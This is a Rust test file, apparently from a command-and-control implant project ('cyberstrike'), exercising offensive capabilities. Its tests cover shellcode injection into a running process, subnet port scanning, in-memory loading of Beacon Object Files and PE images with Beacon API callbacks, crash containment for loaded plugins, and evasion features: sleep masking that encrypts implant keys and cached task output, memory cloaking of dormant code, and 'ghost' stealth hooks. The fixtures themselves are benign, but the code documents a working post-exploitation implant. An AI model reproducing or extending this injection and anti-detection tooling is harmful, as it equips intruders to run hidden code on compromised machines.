    assert!(ext_bool(&st, "supported"));
    assert_eq!(ext_str(&st, "os"), "windows");
    assert_eq!(ext_num(&st, "pid"), own_pid as f64);
    assert_eq!(ext_num(&st, "shellcode_bytes"), 1.0);
    assert_eq!(ext_num(&st, "bytes_written"), 1.0);
    assert!(ext_bool(&st, "allocated"));
    assert!(ext_bool(&st, "executed"));
    assert!(ext_num(&st, "thread_id") > 0.0);

    let err = ext_call("linux.inject", serde_json::json!({"pid": 0, "shellcode_base64": ret_shellcode}))
        .await
        .err()
        .unwrap();
    assert_eq!(err.code, pb::SemanticErrorCode::InvalidParams);
    let err = ext_call("linux.inject", serde_json::json!({"pid": own_pid})).await.err().unwrap();
    assert_eq!(err.code, pb::SemanticErrorCode::InvalidParams);
    let err = ext_call("linux.inject", serde_json::json!({"pid": own_pid, "shellcode_base64": "!!!"}))
        .await
        .err()
        .unwrap();
    assert_eq!(err.code, pb::SemanticErrorCode::InvalidParams);
    let err = ext_call(
        "linux.inject",
        serde_json::json!({"pid": own_pid, "shellcode_base64": ret_shellcode, "timeout_ms": 10}),
    )
    .await
    .err()
    .unwrap();
    assert_eq!(err.code, pb::SemanticErrorCode::InvalidParams);
    let missing = std::env::temp_dir().join("cs-inject-missing.bin");
    let err = ext_call("linux.inject", serde_json::json!({"pid": own_pid, "path": missing.to_string_lossy()}))
        .await
        .err()
        .unwrap();
    assert_eq!(err.code, pb::SemanticErrorCode::NotFound);
}

#[tokio::test]
async fn extras_port_scan_bounds_and_open_port() {
    let ln = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let open_port = ln.local_addr().unwrap().port();
    let closed_port = {
        let l = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
        l.local_addr().unwrap().port()
    };
    let ports = format!("{open_port},{closed_port}");
    let st = ext_call(
        "linux.port_scan",
        serde_json::json!({"cidr": "127.0.0.1", "ports": ports, "timeout_ms": 300, "concurrency": 2}),
    )
    .await
    .expect("port_scan");
    assert!(ext_bool(&st, "supported"));
    assert_eq!(ext_str(&st, "cidr"), "127.0.0.1");
    assert_eq!(ext_num(&st, "hosts_scanned"), 1.0);
    assert_eq!(ext_num(&st, "ports_scanned"), 2.0);
    assert_eq!(ext_num(&st, "attempts"), 2.0);
    assert!(ext_num(&st, "count") >= 1.0);
    let mut found_open = false;
    match bc_field(&st, "open") {
        prost_types::value::Kind::ListValue(list) => {
            for v in &list.values {
                if let Some(prost_types::value::Kind::StructValue(s)) = v.kind.as_ref() {
                    if ext_str(s, "host") == "127.0.0.1" && ext_num(s, "port") == open_port as f64 {
                        found_open = true;
                    }
                }
            }
        }
        _ => panic!("open not a list"),
    }
    assert!(found_open, "open port {open_port} not reported");
    drop(ln);

    // Bounded /16 expansion respects max_hosts and deterministic ordering.
    let st = ext_call(
        "linux.port_scan",
        serde_json::json!({"cidr": "10.0.0.0/16", "ports": format!("{closed_port}"), "max_hosts": 3, "timeout_ms": 50, "concurrency": 3}),
    )
    .await
    .expect("bounded scan");
    assert_eq!(ext_num(&st, "hosts_scanned"), 3.0);
    assert_eq!(ext_num(&st, "attempts"), 3.0);
    match bc_field(&st, "bounded_targets") {
        prost_types::value::Kind::ListValue(list) => {
            let hosts: Vec<String> = list
                .values
                .iter()
                .filter_map(|v| match v.kind.as_ref() {
                    Some(prost_types::value::Kind::StringValue(s)) => Some(s.clone()),
                    _ => None,
                })
                .collect();
            assert_eq!(hosts, vec!["10.0.0.0", "10.0.0.1", "10.0.0.2"]);
        }
        _ => panic!("bounded_targets not a list"),
    }
    // IPv6 loopback single address.
    let st = ext_call(
        "linux.port_scan",
        serde_json::json!({"cidr": "::1", "ports": format!("{closed_port}"), "timeout_ms": 50}),
    )
    .await
    .expect("ipv6 scan");
    assert_eq!(ext_num(&st, "hosts_scanned"), 1.0);

    // Validation errors map to INVALID_PARAMS.
    for bad in [
        serde_json::json!({"cidr": "", "ports": "80"}),
        serde_json::json!({"cidr": "10.0.0.0/8", "ports": "80"}),
        serde_json::json!({"cidr": "127.0.0.1", "ports": ""}),
        serde_json::json!({"cidr": "127.0.0.1", "ports": "1-100"}),
        serde_json::json!({"cidr": "127.0.0.1", "ports": "0"}),
        serde_json::json!({"cidr": "127.0.0.1", "ports": "abc"}),
        serde_json::json!({"cidr": "not-an-ip", "ports": "80"}),
    ] {
        let err = ext_call("linux.port_scan", bad).await.err().unwrap();
        assert_eq!(err.code, pb::SemanticErrorCode::InvalidParams);
    }
}

// ---------------------------------------------------------------------------
// Phase 3 batch 4: BOF (COFF + Beacon API + isolated helper) and BOF-PE
// ---------------------------------------------------------------------------

fn bof_fixture(rel: &str) -> Vec<u8> {
    let base = std::path::Path::new(env!("CARGO_MANIFEST_DIR"));
    std::fs::read(base.join("../../").join(rel)).expect("read fixture")
}

#[test]
fn coff_loader_demo_object_and_errors() {
    let obj = bof_fixture("tests/e2e/testdata/bof_demo.o");
    // bof_demo.c: global=7; go(args,len) = global + helper2(len), helper2(x)=2*x.
    let out = crate::bof::run_in_process(&obj, &vec![0u8; 10], "go").expect("run bof_demo");
    assert_eq!(out.entry, "go");
    assert_eq!(out.return_value, 27);
    let err = crate::bof::run_in_process(&obj, &vec![0u8; 10], "missing")
        .err()
        .expect("missing entry");
    assert!(err.contains("entry symbol"), "err={err}");
    assert!(crate::bof::run_in_process(b"not a coff file", &[], "go").is_err());
    // Truncated object rejected.
    assert!(crate::bof::run_in_process(&obj[..100], &[], "go").is_err());
}

#[cfg(windows)]
#[test]
fn beacon_api_demo_object_exercises_callbacks() {
    let obj = bof_fixture("tests/e2e/testdata/bof_beacon_demo.o");
    // Beacon-packed args: [4-byte header][u32 name_len]["alice"][i32 41][i16 7].
    let mut args: Vec<u8> = Vec::new();
    args.extend_from_slice(&[0, 0, 0, 0]);
    args.extend_from_slice(&6u32.to_le_bytes());
    args.extend_from_slice(b"alice\0");
    args.extend_from_slice(&41i32.to_le_bytes());
    args.extend_from_slice(&7i16.to_le_bytes());
    let out = crate::bof::run_in_process(&obj, &args, "go").expect("run beacon demo");
    let text = out.output;
    assert!(
        text.starts_with("hello alice 41 pid="),
        "unexpected output start: {text:?}"
    );
    assert!(
        text.contains("\nfmt:41\nraw-output\nshort=7 rem=0 kv=1041 gone=0 admin="),
        "unexpected output: {text:?}"
    );
    assert!(
        text.ends_with("spawn=C:\\Windows\\System32\\rundll32.exe\n"),
        "unexpected output tail: {text:?}"
    );
}

#[cfg(all(windows, target_arch = "x86_64"))]
fn compile_c_fixture(dir: &std::path::Path, name: &str, source: &str, shared: bool) -> Option<Vec<u8>> {
    let cc = ["x86_64-w64-mingw32-gcc", "gcc"]
        .iter()
        .find_map(|name| {
            let status = std::process::Command::new(name)
                .arg("--version")
                .stdout(std::process::Stdio::null())
                .stderr(std::process::Stdio::null())
                .status();
            if status.map(|s| s.success()).unwrap_or(false) {
                Some(name.to_string())
            } else {
                None
            }
        })?;
    let src = dir.join(format!("{name}.c"));
    let obj = dir.join(format!("{name}.{}", if shared { "dll" } else { "o" }));
    std::fs::write(&src, source).ok()?;
    let mut cmd = std::process::Command::new(&cc);
    if shared {
        cmd.args(["-shared", "-O2", "-o"]);
    } else {
        cmd.args([
            "-c",
            "-O2",
            "-fno-stack-protector",
            "-fno-asynchronous-unwind-tables",
            "-fno-ident",
            "-mno-stack-arg-probe",
            "-o",
        ]);
    }
    let out = cmd.arg(&obj).arg(&src).output().ok()?;
    if !out.status.success() {
        return None;
    }
    std::fs::read(obj).ok()
}

async fn call_bof_capability(cap: &str, params: serde_json::Value) -> Result<pb::BofResult, crate::capability::CapError> {
    let raw = params.to_string();
    let res = crate::capability::execute(cap, raw.as_bytes()).await?;
    assert_eq!(res.payload_type, "cyberstrike.v1.BofResult");
    Ok(pb::BofResult::decode(res.payload.as_slice()).unwrap())
}

#[cfg(all(target_os = "linux", target_arch = "x86_64"))]
#[tokio::test]
async fn bof_in_process_linux_signal_guard() {
    assert!(crate::crashguard::supported());
    let demo = bof_fixture("tests/e2e/testdata/bof_demo.o");
    let ok = call_bof_capability(
        "linux.bof",
        serde_json::json!({
            "coff_base64": b64(&demo),
            "args_base64": b64(&[0u8, 0, 0, 0]),
            "in_process": true
        }),
    )
    .await
    .expect("in_process normal Linux BOF");
    assert_eq!(ok.return_value, 15);

    // Null-write COFF raises SIGSEGV inside the guarded closure; the signal
    // handler restores the saved context and the capability returns
    // PLUGIN_CRASHED instead of killing the Workhorse.
    let crash = bof_fixture("tests/e2e/testdata/bof_crash.o");
    let err = call_bof_capability(
        "linux.bof",
        serde_json::json!({"coff_base64": b64(&crash), "in_process": true}),
    )
    .await
    .err()
    .expect("crashing in-process Linux BOF should fail");
    assert_eq!(err.code, pb::SemanticErrorCode::PluginCrashed, "err={}", err.detail);
    assert!(err.detail.contains("plugin crashed"), "err={}", err.detail);
    assert!(err.detail.contains("signal 11"), "err={}", err.detail);

    // Workhorse state remains usable after the recovered crash.
    let ok2 = call_bof_capability(
        "linux.bof",
        serde_json::json!({
            "coff_base64": b64(&demo),
            "args_base64": b64(&[0u8, 0, 0, 0]),
            "in_process": true
        }),
    )
    .await
    .expect("Linux BOF after guarded crash");
    assert_eq!(ok2.return_value, 15);

    // Direct closure guard also recovers from an invalid memory write.
    let direct = crate::crashguard::run_guarded(|| {
        let p = std::hint::black_box(std::ptr::null_mut::<u8>());
        unsafe { std::ptr::write_volatile(p, 1) };
        7u32
    });
    assert!(direct.is_err(), "direct null write should be contained");
    assert!(crate::crashguard::run_guarded(|| 9u32).is_ok());
}

#[cfg(all(windows, target_arch = "x86_64"))]
#[tokio::test]
async fn bof_in_process_veh_crash_containment_and_bof_pe_crash() {
    let dir = std::env::temp_dir().join(format!("cs-bof-crash-test-{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&dir);
    std::fs::create_dir_all(&dir).unwrap();

    // Normal in-process COFF still works under the guard.
    let demo = bof_fixture("tests/e2e/testdata/bof_demo.o");
    let ok = call_bof_capability(
        "linux.bof",
        serde_json::json!({"coff_base64": b64(&demo), "args_base64": b64(&[0u8, 0, 0, 0]), "in_process": true}),
    )
    .await
    .expect("in_process normal BOF");
    assert_eq!(ok.return_value, 15);

    // A crashing COFF (null write) must be contained by the VEH guard.
    let crash_src = r#"
long long go(void *args, int len) {
  (void)args;
  volatile int *p = 0;
  *p = 1;
  return len;
}
"#;
    let crash_obj = match compile_c_fixture(&dir, "crash", crash_src, false) {
        Some(v) => v,
        None => {
            eprintln!("skipping in-process crash test: no mingw compiler on PATH");
            let _ = std::fs::remove_dir_all(&dir);
            return;
        }
    };
    let err = call_bof_capability(
        "linux.bof",
        serde_json::json!({"coff_base64": b64(&crash_obj), "in_process": true}),
    )
    .await
    .err()
    .expect("crashing in-process BOF should fail");
    assert_eq!(err.code, pb::SemanticErrorCode::PluginCrashed, "err={}", err.detail);
    assert!(err.detail.contains("plugin crashed"), "err={}", err.detail);
    assert!(err.detail.to_ascii_lowercase().contains("c0000005"), "err={}", err.detail);

    // Workhorse state/TLS and plugin execution remain usable after the crash.
    let ok2 = call_bof_capability(
        "linux.bof",
        serde_json::json!({"coff_base64": b64(&demo), "args_base64": b64(&[0u8, 0, 0, 0]), "in_process": true}),
    )
    .await
    .expect("BOF after guarded crash");
    assert_eq!(ok2.return_value, 15);

    // Streaming Beacon sink receives live output without waiting for exit.
    let beacon = bof_fixture("tests/e2e/testdata/bof_beacon_demo.o");
    let mut packed: Vec<u8> = Vec::new();
    packed.extend_from_slice(&[0, 0, 0, 0]);
    packed.extend_from_slice(&6u32.to_le_bytes());
    packed.extend_from_slice(b"alice\0");
    packed.extend_from_slice(&41i32.to_le_bytes());
    packed.extend_from_slice(&7i16.to_le_bytes());
    let captured = std::sync::Arc::new(std::sync::Mutex::new(Vec::<u8>::new()));
    let cap2 = captured.clone();
    let outcome = crate::bof::run_in_process_with_sink(
        &beacon,
        &packed,
        "go",
        Some(Box::new(move |chunk: &[u8]| {
            cap2.lock().unwrap().extend_from_slice(chunk);
        })),
    )
    .expect("beacon BOF with sink");
    let seen = String::from_utf8_lossy(&captured.lock().unwrap()).into_owned();
    assert!(seen.contains("hello alice 41 pid="), "streamed output missing greeting: {seen:?}");
    assert!(seen.contains("raw-output"), "streamed output missing raw-output: {seen:?}");
    assert!(outcome.output.contains("raw-output"), "final output missing raw-output");

    // BOF-PE crash containment: null write in a DLL entry is caught too.
    let pe_crash_src = r#"
#include <windows.h>
__declspec(dllexport) int go(const char *args, int len) {
  (void)args;
  volatile int *p = 0;
  *p = 1;
  return len;
}
"#;
    if let Some(dll) = compile_c_fixture(&dir, "crashpe", pe_crash_src, true) {
        let err = ext_call("linux.bof_pe", serde_json::json!({"pe_base64": b64(&dll)}))
            .await
            .err()
            .expect("crashing BOF-PE should fail");
        assert_eq!(err.code, pb::SemanticErrorCode::PluginCrashed, "err={}", err.detail);
        assert!(err.detail.contains("plugin crash") || err.detail.contains("plugin crashed"), "err={}", err.detail);
        // Normal BOF-PE still runs afterwards.
        if let Some(image) = build_pe_fixture(&dir) {
            let out_path = dir.join("after_crash.txt");
            let st = ext_call(
                "linux.bof_pe",
                serde_json::json!({"pe_base64": b64(&image), "args": out_path.to_string_lossy()}),
            )
            .await
            .expect("BOF-PE after guarded crash");
            assert!(ext_bool(&st, "supported"));
        }
    }
    let _ = std::fs::remove_dir_all(&dir);
}

#[tokio::test]
async fn bof_capability_parameter_validation() {
    let demo = bof_fixture("tests/e2e/testdata/bof_demo.o");
    let demo_path = std::path::Path::new(env!("CARGO_MANIFEST_DIR"))
        .join("../../tests/e2e/testdata/bof_demo.o")
        .to_string_lossy()
        .to_string();

    // Coff source / args / timeout validation (no helper is spawned).
    let err = ext_call("linux.bof", serde_json::json!({})).await.err().unwrap();
    assert_eq!(err.code, pb::SemanticErrorCode::InvalidParams);
    let err = ext_call("linux.bof", serde_json::json!({"coff_base64": "!!!"}))
        .await
        .err()
        .unwrap();
    assert_eq!(err.code, pb::SemanticErrorCode::InvalidParams);
    let err = ext_call(
        "linux.bof",
        serde_json::json!({"coff_base64": b64(&demo), "timeout_ms": 700000}),
    )
    .await
    .err()
    .unwrap();
    assert_eq!(err.code, pb::SemanticErrorCode::InvalidParams);
    let err = ext_call(
        "linux.bof",
        serde_json::json!({"coff_base64": b64(&demo), "timeout_ms": 0}),
    )
    .await
    .err()
    .unwrap();
    assert_eq!(err.code, pb::SemanticErrorCode::InvalidParams);
    let err = ext_call(
        "linux.bof",
        serde_json::json!({"path": demo_path, "args_base64": "***"}),
    )
    .await
    .err()
    .unwrap();
    assert_eq!(err.code, pb::SemanticErrorCode::InvalidParams);
    let err = ext_call("linux.bof", serde_json::json!({"path": demo_path, "args_base64": 5}))
        .await
        .err()
        .unwrap();
    assert_eq!(err.code, pb::SemanticErrorCode::InvalidParams);
    let err = ext_call("linux.bof", serde_json::json!({"path": "/no/such/file.o"}))
        .await
        .err()
        .unwrap();
    assert_eq!(err.code, pb::SemanticErrorCode::NotFound);
    let err = ext_call("linux.bof", serde_json::json!({"path": demo_path, "in_process": "yes"}))
        .await
        .err()
        .unwrap();
    assert_eq!(err.code, pb::SemanticErrorCode::InvalidParams);

    // Async BOF job validation.
    for (label, params) in [
        ("unknown-action", serde_json::json!({"action": "explode"})),
        ("missing-job", serde_json::json!({"action": "poll"})),
        ("bad-job", serde_json::json!({"action": "stop", "job_id": "bad id"})),
        ("missing-module", serde_json::json!({"action": "start"})),
        ("bad-timeout", serde_json::json!({"path": demo_path, "timeout_ms": 100})),
        ("start-with-job", serde_json::json!({"path": demo_path, "job_id": "j1"})),
        ("list-with-job", serde_json::json!({"action": "list", "job_id": "j1"})),
        ("poll-with-path", serde_json::json!({"action": "poll", "job_id": "j1", "path": demo_path})),
        ("unknown-key", serde_json::json!({"action": "list", "bogus": 1})),
        ("bad-offset", serde_json::json!({"action": "poll", "job_id": "j1", "offset": -1})),
    ] {
        let err = ext_call("linux.bof_async", params)
            .await
            .err()
            .unwrap_or_else(|| panic!("{label}: invalid async params accepted"));
        assert_eq!(err.code, pb::SemanticErrorCode::InvalidParams, "{label}");
    }
    let err = ext_call("linux.bof_async", serde_json::json!({"action": "poll", "job_id": "missing"}))
        .await
        .err()
        .unwrap();
    assert_eq!(err.code, pb::SemanticErrorCode::NotFound);

    // BOF-PE validation happens before any native load.
    for (label, params) in [
        ("neither", serde_json::json!({})),
        ("both", serde_json::json!({"path": "a.dll", "pe_base64": "TQ=="})),
        ("bad-b64", serde_json::json!({"pe_base64": "***"})),
        ("bad-entry", serde_json::json!({"pe_base64": "TQ==", "entry": "bad entry;"})),
        ("long-entry", serde_json::json!({"pe_base64": "TQ==", "entry": "e".repeat(129)})),
        ("bad-args-b64", serde_json::json!({"pe_base64": "TQ==", "args_base64": "***"})),
        ("oversized-path", serde_json::json!({"path": "a".repeat(1100)})),
    ] {
        let err = ext_call("linux.bof_pe", params)
            .await
            .err()
            .unwrap_or_else(|| panic!("{label}: invalid params accepted"));
        assert_eq!(err.code, pb::SemanticErrorCode::InvalidParams, "{label}");
    }
    #[cfg(not(all(windows, target_arch = "x86_64")))]
    {
        let st = ext_call("linux.bof_pe", serde_json::json!({"pe_base64": "TQ=="}))
            .await
            .expect("unsupported bof_pe result");
        assert!(!ext_bool(&st, "supported"));
    }
}

#[cfg(all(windows, target_arch = "x86_64"))]
fn build_pe_fixture(dir: &std::path::Path) -> Option<Vec<u8>> {
    let cc = ["x86_64-w64-mingw32-gcc", "gcc"]
        .iter()
        .find_map(|name| {
            let status = std::process::Command::new(name).arg("--version").stdout(std::process::Stdio::null()).stderr(std::process::Stdio::null()).status();
            if status.map(|s| s.success()).unwrap_or(false) { Some(name.to_string()) } else { None }
        })?;
    let src = dir.join("fixture.c");
    std::fs::write(
        &src,
        r#"
#include <windows.h>
__declspec(dllexport) int go(const char *args, int len) {
  if (!args) return -1;
  HANDLE h = CreateFileA(args, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
  if (h == INVALID_HANDLE_VALUE) return -2;
  DWORD written = 0;
  if (!WriteFile(h, args, (DWORD)len, &written, NULL)) { CloseHandle(h); return -3; }
  CloseHandle(h);
  return (int)written + 4000;
}
"#,
    )
    .ok()?;
    let dll = dir.join("fixture.dll");
    let out = std::process::Command::new(&cc)
        .args(["-shared", "-O2", "-o"])
        .arg(&dll)
        .arg(&src)
        .output()
        .ok()?;
    if !out.status.success() {
        return None;
    }
    std::fs::read(&dll).ok()
}

#[cfg(all(windows, target_arch = "x86_64"))]
#[tokio::test]
async fn bof_pe_in_memory_call_and_unknown_export() {
    let dir = std::env::temp_dir().join(format!("cs-bofpe-test-{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&dir);
    std::fs::create_dir_all(&dir).unwrap();
    let Some(image) = build_pe_fixture(&dir) else {
        let _ = std::fs::remove_dir_all(&dir);
        eprintln!("skipping bof_pe fixture test: no gcc/mingw compiler on PATH");
        return;
    };
    let out_path = dir.join("bof_pe_output.txt");
    let out_str = out_path.to_string_lossy().to_string();

    let st = ext_call(
        "linux.bof_pe",
        serde_json::json!({"pe_base64": b64(&image), "args": out_str}),
    )
    .await
    .expect("bof_pe call");
    assert!(ext_bool(&st, "supported"));
    assert_eq!(ext_str(&st, "os"), "windows");
    assert_eq!(ext_str(&st, "arch"), "amd64");
    assert_eq!(ext_str(&st, "entry"), "go");
    assert_eq!(ext_num(&st, "return_value"), (out_str.len() + 4000) as f64);
    assert!(ext_num(&st, "imports") >= 1.0);
    assert!(ext_num(&st, "image_size") >= 4096.0);
    assert!(ext_str(&st, "image_base").starts_with("0x"));
    assert_eq!(ext_num(&st, "args_len"), out_str.len() as f64);
    assert_eq!(std::fs::read(&out_path).unwrap(), out_path.to_string_lossy().as_bytes());

    // Raw args bytes variant.
    let st = ext_call(
        "linux.bof_pe",
        serde_json::json!({
            "pe_base64": b64(&image),
            "args_base64": b64(out_str.as_bytes()),
        }),
    )
    .await
    .expect("bof_pe args_base64 call");
    assert!(ext_bool(&st, "supported"));

    // Path variant.
    let dll_path = dir.join("fixture.dll");
    std::fs::write(&dll_path, &image).unwrap();
    let st = ext_call(
        "linux.bof_pe",
        serde_json::json!({"path": dll_path.to_string_lossy(), "args": out_str, "entry": "go"}),
    )
    .await
    .expect("bof_pe path call");
    assert!(ext_bool(&st, "supported"));
    assert_eq!(ext_num(&st, "return_value"), (out_str.len() + 4000) as f64);

    // Unknown export and invalid images fail with INTERNAL from the loader.
    let err = ext_call(
        "linux.bof_pe",
        serde_json::json!({"pe_base64": b64(&image), "args": out_str, "entry": "missing"}),
    )
    .await
    .err()
    .unwrap();
    assert_eq!(err.code, pb::SemanticErrorCode::Internal);
    assert!(err.detail.contains("export"), "err={}", err.detail);
    let err = ext_call("linux.bof_pe", serde_json::json!({"pe_base64": b64(b"not-a-pe")}))
        .await
        .err()
        .unwrap();
    assert_eq!(err.code, pb::SemanticErrorCode::Internal);
    let _ = std::fs::remove_dir_all(&dir);
}


// ---------------------------------------------------------------------------
// Phase 3 final batch: sleep mask / stealth / ghost profile hooks
// ---------------------------------------------------------------------------

#[test]
fn mutation_fingerprint_matches_buildfactory_contract() {
    assert_eq!(crate::mutation_fingerprint_for("111", 2), "1e35b45825ea152c");
    assert_ne!(
        crate::mutation_fingerprint_for("111", 2),
        crate::mutation_fingerprint_for("222", 2)
    );
    assert_ne!(
        crate::mutation_fingerprint_for("111", 2),
        crate::mutation_fingerprint_for("111", 1)
    );
}

#[tokio::test]
async fn sleepmask_seals_restores_rotates_client_and_ring() {
    let raw = serde_json::json!({
        "listener_id": "l-1",
        "server_url": "http://127.0.0.1:1",
        "implant_uuid": "imp-1",
        "private_key": b64(&[1u8; 32]),
        "server_public_key": b64(&[2u8; 32]),
        "cold_root_public_key": b64(&[3u8; 32]),
        "sleep_sec": 1,
        "jitter_pct": 0,
        "kill_date_unix": 0
    });
    let mut cfg: ImplantConfig = serde_json::from_value(raw).unwrap();
    cfg.config_path = String::new();
    let cfg2 = cfg.clone();
    let mut client = crate::client::Client::new(cfg).expect("client");
    client.set_test_cipher_state(Some([9u8; 32]), Some([8u8; 32]), 7, 3);
    let (mut rt, _rx, notify) = crate::runtime::TaskRuntime::new(2);
    let done = crate::runtime::CompletedTask {
        task_id: "ring-task".into(),
        result: pb::TaskResult {
            task_id: "ring-task".into(),
            error_code: pb::SemanticErrorCode::Ok as i32,
            payload: b"cached-secret-payload".to_vec(),
            payload_type: "x".into(),
            result_artifact_id: String::new(),
            completed_at: None,
            detail: String::new(),
        },
    };
    assert!(rt.on_completed(done).is_some());
    let before_state = client.serialize_sleep_state();
    assert_eq!(
        rt.cached_payload("ring-task").as_deref(),
        Some(&b"cached-secret-payload"[..])
    );

    let mut guard = crate::sleepmask::seal_sleep_state(&mut client, &mut rt).expect("seal");
    // Client key material and cached ring payload are masked while asleep.
    let masked_state = client.serialize_sleep_state();
    assert_ne!(masked_state, before_state);
    assert_eq!(masked_state[1], 0, "send cipher flag must be cleared while sealed");
    let sealed_ring = rt.cached_payload("ring-task").unwrap();
    assert_ne!(sealed_ring, b"cached-secret-payload");

    // Rotating re-encrypts the sealed blob and ring under a fresh pinned key.
    guard.rotate(&mut rt).expect("rotate");
    let rotated_ring = rt.cached_payload("ring-task").unwrap();
    assert_ne!(rotated_ring, sealed_ring);
    assert_ne!(rotated_ring, b"cached-secret-payload");
    guard.restore(&mut client, &mut rt).expect("restore");
    assert_eq!(client.serialize_sleep_state(), before_state);
    assert_eq!(
        rt.cached_payload("ring-task").as_deref(),
        Some(&b"cached-secret-payload"[..])
    );
    drop(guard);

    // A tampered sealed blob fails restore and leaves the state masked.
    let mut guard2 = crate::sleepmask::seal_sleep_state(&mut client, &mut rt).expect("seal2");
    let masked_state2 = client.serialize_sleep_state();
    guard2.tamper_sealed(30);
    assert!(guard2.restore(&mut client, &mut rt).is_err());
    assert_eq!(client.serialize_sleep_state(), masked_state2);
    assert_ne!(rt.cached_payload("ring-task").unwrap(), b"cached-secret-payload");
    drop(guard2);

    // Idle sleep helper honors a short duration, preflight is a no-op outside
    // the ghost+windows build, and a tampered/garbage restore payload fails.
    assert!(crate::ghost::sleep_with_guard(std::time::Duration::from_millis(1), &notify, None, &mut rt).await);
    assert!(crate::ghost::sleep_with_guard(std::time::Duration::ZERO, &notify, None, &mut rt).await);
    assert!(crate::ghost::preflight().is_ok());
    let mut probe = crate::client::Client::new(cfg2).expect("probe client");
    assert!(probe.restore_sleep_state(b"garbage").is_err());
    assert!(probe.restore_sleep_state(&[1u8; 5]).is_err());
}

#[tokio::test]
async fn sleepmask_deep_cloak_safepoint_and_memcloak() {
    use crate::memcloak::{CodeCloak, SecretPage};
    use crate::memledger::{
        register_region, snapshot, unregister_region, CloakPolicy, RegionProtect, RegionTier,
    };
    use crate::safepoint::{
        active_workers, begin_sleep, begin_sleep_with, classify, deep_active, worker_enter,
        SleepTier, DEEP_SLEEP_MIN,
    };
    use std::time::Duration;

    // --- safepoint classification and bounded quiescence gate ---
    assert_eq!(SleepTier::Active.as_str(), "L1_active");
    assert_eq!(SleepTier::Light.as_str(), "L2_light");
    assert_eq!(SleepTier::Deep.as_str(), "L3_deep");
    assert_eq!(classify(Duration::ZERO, false, false, 0).0, SleepTier::Active);
    assert_eq!(classify(DEEP_SLEEP_MIN, true, false, 0).0, SleepTier::Light);
    assert_eq!(classify(DEEP_SLEEP_MIN, false, true, 0).0, SleepTier::Light);
    assert_eq!(classify(DEEP_SLEEP_MIN, false, false, 1).0, SleepTier::Light);
    assert_eq!(classify(Duration::from_secs(4), false, false, 0).0, SleepTier::Light);
    assert_eq!(classify(DEEP_SLEEP_MIN, false, false, 0).0, SleepTier::Deep);
    let before_workers = active_workers();
    {
        let _g = worker_enter();
        assert!(active_workers() > before_workers);
    }
    assert_eq!(active_workers(), before_workers);
    let active = begin_sleep(Duration::from_secs(5), true, false);
    assert_eq!(active.tier(), SleepTier::Light);
    drop(active);
    let short = begin_sleep(Duration::from_millis(500), false, false);
    assert_eq!(short.tier(), SleepTier::Light);
    drop(short);
    {
        let deep = begin_sleep_with(Duration::from_secs(5), false, false, || 0, Duration::from_millis(10));
        assert_eq!(deep.tier(), SleepTier::Deep);
        assert!(deep.is_deep());
        assert!(deep_active());
        assert!(!deep.reason().is_empty());
        drop(deep);
        assert!(!deep_active());
    }
    // Bounded wait: worker appears between classification and the re-check ->
    // downgrade to Light instead of waiting indefinitely.
    let calls = std::cell::Cell::new(0usize);
    let timed_out = begin_sleep_with(
        Duration::from_secs(5),
        false,
        false,
        || {
            let n = calls.get();
            calls.set(n + 1);
            if n == 0 { 0 } else { 1 }
        },
        Duration::from_millis(5),
    );
    assert_eq!(timed_out.tier(), SleepTier::Light);
    assert_eq!(timed_out.reason(), "safepoint timeout");
    drop(timed_out);

    // --- page-isolated secret heap protection ---
    let mut page = SecretPage::new_zeroed(64, "test_secret_page").expect("secret page");
    assert_eq!(page.len(), 0);
    page.write(b"top-secret-state").expect("secret write");
    assert_eq!(page.as_slice().expect("secret read"), b"top-secret-state");
    let secret_id = page.region_id();
    assert!(snapshot().iter().any(|r| r.id == secret_id && r.tier == RegionTier::Secret));
    page.cloak_no_access().expect("secret cloak");
    assert!(page.is_cloaked());
    assert!(page.as_slice().is_err());
    assert!(page.write(b"x").is_err());
    page.uncloak_rw().expect("secret uncloak");
    assert!(!page.is_cloaked());
    assert_eq!(page.as_slice().expect("secret read2"), b"top-secret-state");
    drop(page);
    assert!(snapshot().iter().all(|r| r.id != secret_id));

    // --- dormant code-region cloak (parked uniform-protection region) ---
    let mut code_page = SecretPage::new_zeroed(4096, "test_code_page").expect("code page");
    let pattern: Vec<u8> = (0..4096).map(|i| ((i * 37 + 11) & 0xff) as u8).collect();
    code_page.write(&pattern).expect("code write");
    let code_base = code_page.base_addr();
    let parked_id = register_region(
        code_base,
        4096,
        RegionTier::CodeModule,
        CloakPolicy::DeepEncrypt,
        RegionProtect::ReadWrite,
        true,
        "dormant_test_code",
    );
    // Active (non-parked) and mixed-protection regions must never be cloaked.
    let active_id = register_region(
        code_base,
        4096,
        RegionTier::CodeModule,
        CloakPolicy::DeepEncrypt,
        RegionProtect::ReadWrite,
        false,
        "active_test_code",
    );
    let mixed_id = register_region(
        code_base,
        4096,
        RegionTier::CodeModule,
        CloakPolicy::DeepEncrypt,
        RegionProtect::Mixed,
        true,
        "dormant_mixed_code",
    );
    let mut cloak = CodeCloak::cloak_dormant().expect("code cloak");
    assert_eq!(cloak.region_count(), 1);
    assert!(cloak.is_cloaked());
    let cloaked_bytes = code_page.as_slice().expect("cloaked read").to_vec();
    assert_ne!(cloaked_bytes, pattern);
    cloak.restore_all().expect("code uncloak");
    assert!(!cloak.is_cloaked());
    assert_eq!(code_page.as_slice().expect("restored read"), &pattern[..]);
    unregister_region(parked_id);
    unregister_region(active_id);
    unregister_region(mixed_id);
    let empty_cloak = CodeCloak::cloak_dormant().expect("empty cloak");
    assert_eq!(empty_cloak.region_count(), 0);
    drop(empty_cloak);
    drop(code_page);

    // --- SleepGuard deep cloak: secret page protected, rotate works while
    // cloaked, uncloak restores access and the client state recovers ---
    let raw = serde_json::json!({
        "listener_id": "l-1",
        "server_url": "http://127.0.0.1:1",
        "implant_uuid": "imp-1",
        "private_key": b64(&[1u8; 32]),
        "server_public_key": b64(&[2u8; 32]),
        "sleep_sec": 1,
        "jitter_pct": 0,
        "kill_date_unix": 0
    });
    let mut cfg: ImplantConfig = serde_json::from_value(raw).unwrap();
    cfg.config_path = String::new();
    let mut client = crate::client::Client::new(cfg).expect("client");
    client.set_test_cipher_state(Some([9u8; 32]), Some([8u8; 32]), 7, 3);
    let (mut rt, _rx, _notify) = crate::runtime::TaskRuntime::new(2);
